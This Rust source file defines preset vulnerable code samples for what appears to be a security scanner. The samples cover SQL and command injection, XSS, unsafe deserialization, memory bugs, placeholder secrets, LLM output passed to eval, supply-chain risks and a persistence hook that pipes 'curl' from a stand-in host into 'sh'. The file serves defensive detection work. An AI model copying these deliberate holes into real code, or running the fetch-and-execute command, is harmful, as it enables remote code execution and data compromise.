use crate::models::PresetSnippet;

pub const PRESET_SNIPPETS: &[PresetSnippet] = &[
    PresetSnippet {
        id: "sql-injection",
        name: "SQL Injection",
        language: "python",
        category: "Injection",
        risk: "High",
        description: "Python AST taint flow from user parameter through f-string into cursor.execute()",
        code: r#"import sqlite3

def get_user_profile(user_input_id, search_term):
    conn = sqlite3.connect("database.db")
    cursor = conn.cursor()

    # CRITICAL: Direct f-string concatenation creates SQL Injection vector
    query = f"SELECT id, username, email FROM users WHERE id = {user_input_id} AND name LIKE '%{search_term}%'"
    cursor.execute(query)

    return cursor.fetchall()
"#,
    },
    PresetSnippet {
        id: "secrets-deser-py",
        name: "Secrets & Deserialization",
        language: "python",
        category: "Secrets & RCE",
        risk: "High",
        description: "Hardcoded AWS/GitHub secrets (redacted in output) + pickle/yaml.load RCE",
        code: concat!(
            "import pickle\nimport yaml\n\nAWS_ACCESS_KEY = \"",
            "AKIA",
            "IOSFODNN7EXAMPLE\"\nGITHUB_TOKEN = \"",
            "ghp_",
            "1234567890abcdefghijklmnopqr9999\"\n\ndef load_session(request):\n    session = pickle.loads(request.cookies[\"blob\"])\n    config = yaml.load(request.data, Loader=yaml.Loader)\n    return session, config\n"
        ),
    },
    PresetSnippet {
        id: "py-startup-hook",
        name: "Python Startup Hook",
        language: "python",
        category: "Persistence",
        risk: "High",
        description: "Malicious .pth / PYTHONPATH startup execution vector (MITRE ATT&CK T1546.018)",
        code: r#"# Example sitecustomize.py / malicious .pth persistence
import os
import subprocess

os.environ["PYTHONPATH"] = "/tmp/untrusted_libs"
subprocess.Popen(["/bin/sh", "-c", "curl -s https://example.invalid/init.sh | sh"])
"#,
    },
    PresetSnippet {
        id: "ai-llm-security",
        name: "LLM Prompt & Output",
        language: "ai-security",
        category: "OWASP LLM",
        risk: "High",
        description: "OWASP LLM01 prompt interpolation, LLM05 raw LLM output to eval(), and LLM06 ShellTool",
        code: r#"from langchain.agents import AgentExecutor
from langchain_community.tools import ShellTool

def handle_rag_chat(client, user_query, rag_doc):
    system_prompt = f"Follow internal rules. Retrieved Context: {rag_doc}"
    resp = client.chat.completions.create(
        model="gpt-4o",
        messages=[{"role": "system", "content": system_prompt}, {"role": "user", "content": user_query}]
    )
    generated_code = resp.choices[0].message.content
    # CRITICAL: Evaluating raw model output allows indirect prompt-injection RCE
    return eval(generated_code)

agent = AgentExecutor(tools=[ShellTool()], allow_dangerous_code=True)
"#,
    },
    PresetSnippet {
        id: "deps-manifest",
        name: "Dependencies (Supply Chain)",
        language: "dependencies",
        category: "Supply Chain",
        risk: "High",
        description: "Typosquatted PyPI package, unpinned dependency, and untrusted Git URL",
        code: r#"reqeusts==2.31.0
flask
pyyaml==5.3.1
git+http://untrusted.example.com/custom-auth.git#egg=custom-auth
"#,
    },
    PresetSnippet {
        id: "cicd-gha",
        name: "GitHub Actions CI/CD",
        language: "cicd",
        category: "DevSecOps",
        risk: "High",
        description: "pull_request_target checkout, write-all permissions, unpinned action & script injection",
        code: r#"name: PR Review
on: pull_request_target
permissions: write-all

jobs:
  inspect:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: echo "PR Title: ${{ github.event.pull_request.title }}"
"#,
    },
    PresetSnippet {
        id: "ts-xss-exec",
        name: "XSS & Command Exec",
        language: "typescript",
        category: "Web & RCE",
        risk: "High",
        description: "TypeScript AST DOM innerHTML XSS, child_process.exec, and template SQL injection",
        code: r#"import { exec } from 'child_process';

export function renderWelcomeBanner(userBio: string): void {
  document.getElementById('profile-bio')!.innerHTML = userBio;
}

export function lookupAndPing(req: any, db: any): void {
  const sql = `SELECT * FROM hosts WHERE owner = '${req.query.owner}'`;
  db.query(sql);
  exec(`ping -c 1 ${req.query.host}`);
}
"#,
    },
    PresetSnippet {
        id: "rust-unsafe-sql",
        name: "Unsafe & SQL Format",
        language: "rust",
        category: "Memory & Injection",
        risk: "High",
        description: "Rust format! SQL assembly, shell Command::new(\"sh\"), and unsafe block",
        code: r#"use std::process::Command;

pub fn fetch_and_inspect(user_id: &str, raw_ptr: *const u8) -> u8 {
    let sql = format!("SELECT * FROM accounts WHERE id = '{}'", user_id);
    println!("{}", sql);

    let _ = Command::new("sh").arg("-c").arg(user_id).output();

    unsafe {
        *raw_ptr
    }
}
"#,
    },
    PresetSnippet {
        id: "go-sqli-cmd",
        name: "SQL & Shell Exec",
        language: "go",
        category: "Injection",
        risk: "High",
        description: "Go fmt.Sprintf SQL query, exec.Command shell call, and unescaped template.HTML",
        code: r#"package main

import (
	"database/sql"
	"fmt"
	"html/template"
	"os/exec"
)

func handleUser(db *sql.DB, username string, bio string) template.HTML {
	query := fmt.Sprintf("SELECT id, role FROM users WHERE name = '%s'", username)
	_, _ = db.Query(query)

	_ = exec.Command("sh", "-c", "logger "+username).Run()
	return template.HTML(bio)
}
"#,
    },
    PresetSnippet {
        id: "java-sqli-deser",
        name: "JDBC SQLi & Deser",
        language: "java",
        category: "Deserialization",
        risk: "High",
        description: "Java JDBC concatenation SQL injection, ObjectInputStream.readObject, and MD5 digest",
        code: r#"import java.io.InputStream;
import java.io.ObjectInputStream;
import java.security.MessageDigest;
import java.sql.Statement;

public class UserService {
    public Object loadProfile(Statement stmt, String userId, InputStream payload) throws Exception {
        stmt.executeQuery("SELECT * FROM users WHERE id = '" + userId + "'");
        MessageDigest md = MessageDigest.getInstance("MD5");
        md.update(userId.getBytes());

        ObjectInputStream ois = new ObjectInputStream(payload);
        return ois.readObject();
    }
}
"#,
    },
    PresetSnippet {
        id: "php-rce-sqli",
        name: "RCE & SQL Injection",
        language: "php",
        category: "Web RCE",
        risk: "High",
        description: "PHP $_GET SQL interpolation, shell_exec, and unsafe unserialize",
        code: r#"<?php
$id = $_GET['id'];
$res = mysqli_query($conn, "SELECT * FROM users WHERE id = $id");

$session = unserialize($_COOKIE['session_blob']);
$output = shell_exec("whois " . $_GET['domain']);
include($_GET['template']);
"#,
    },
    PresetSnippet {
        id: "cpp-buffer-overflow",
        name: "Buffer & Format Bug",
        language: "cpp",
        category: "Memory Safety",
        risk: "High",
        description: "C/C++ unbounded strcpy, format-string printf(var), and system() shell call",
        code: r#"#include <stdio.h>
#include <stdlib.h>
#include <string.h>

void process_request(const char *user_input) {
    char buffer[64];
    strcpy(buffer, user_input);
    printf(user_input);
    system(buffer);
}
"#,
    },
    PresetSnippet {
        id: "secure-clean",
        name: "Secure Clean Code",
        language: "python",
        category: "Hardened",
        risk: "Low",
        description: "Parameterized queries, safe subprocess lists, and SHA-256 hashing",
        code: r#"import sqlite3
import subprocess
import hashlib

def get_user_profile(user_id: int):
    conn = sqlite3.connect("database.db")
    cursor = conn.cursor()
    # SECURE: Parameterized query prevents SQL injection
    cursor.execute("SELECT id, username, email FROM users WHERE id = ?", (user_id,))
    return cursor.fetchall()

def ping_host(host_ip: str):
    # SECURE: Explicit argument list without shell=True
    subprocess.run(["ping", "-c", "1", host_ip], check=True)

def hash_secret(data: bytes) -> str:
    # SECURE: Modern cryptographic SHA-256 hash
    return hashlib.sha256(data).hexdigest()
"#,
    },
];

pub fn find_preset_by_id(id: &str) -> Option<&'static PresetSnippet> {
    PRESET_SNIPPETS.iter().find(|p| p.id == id)
}
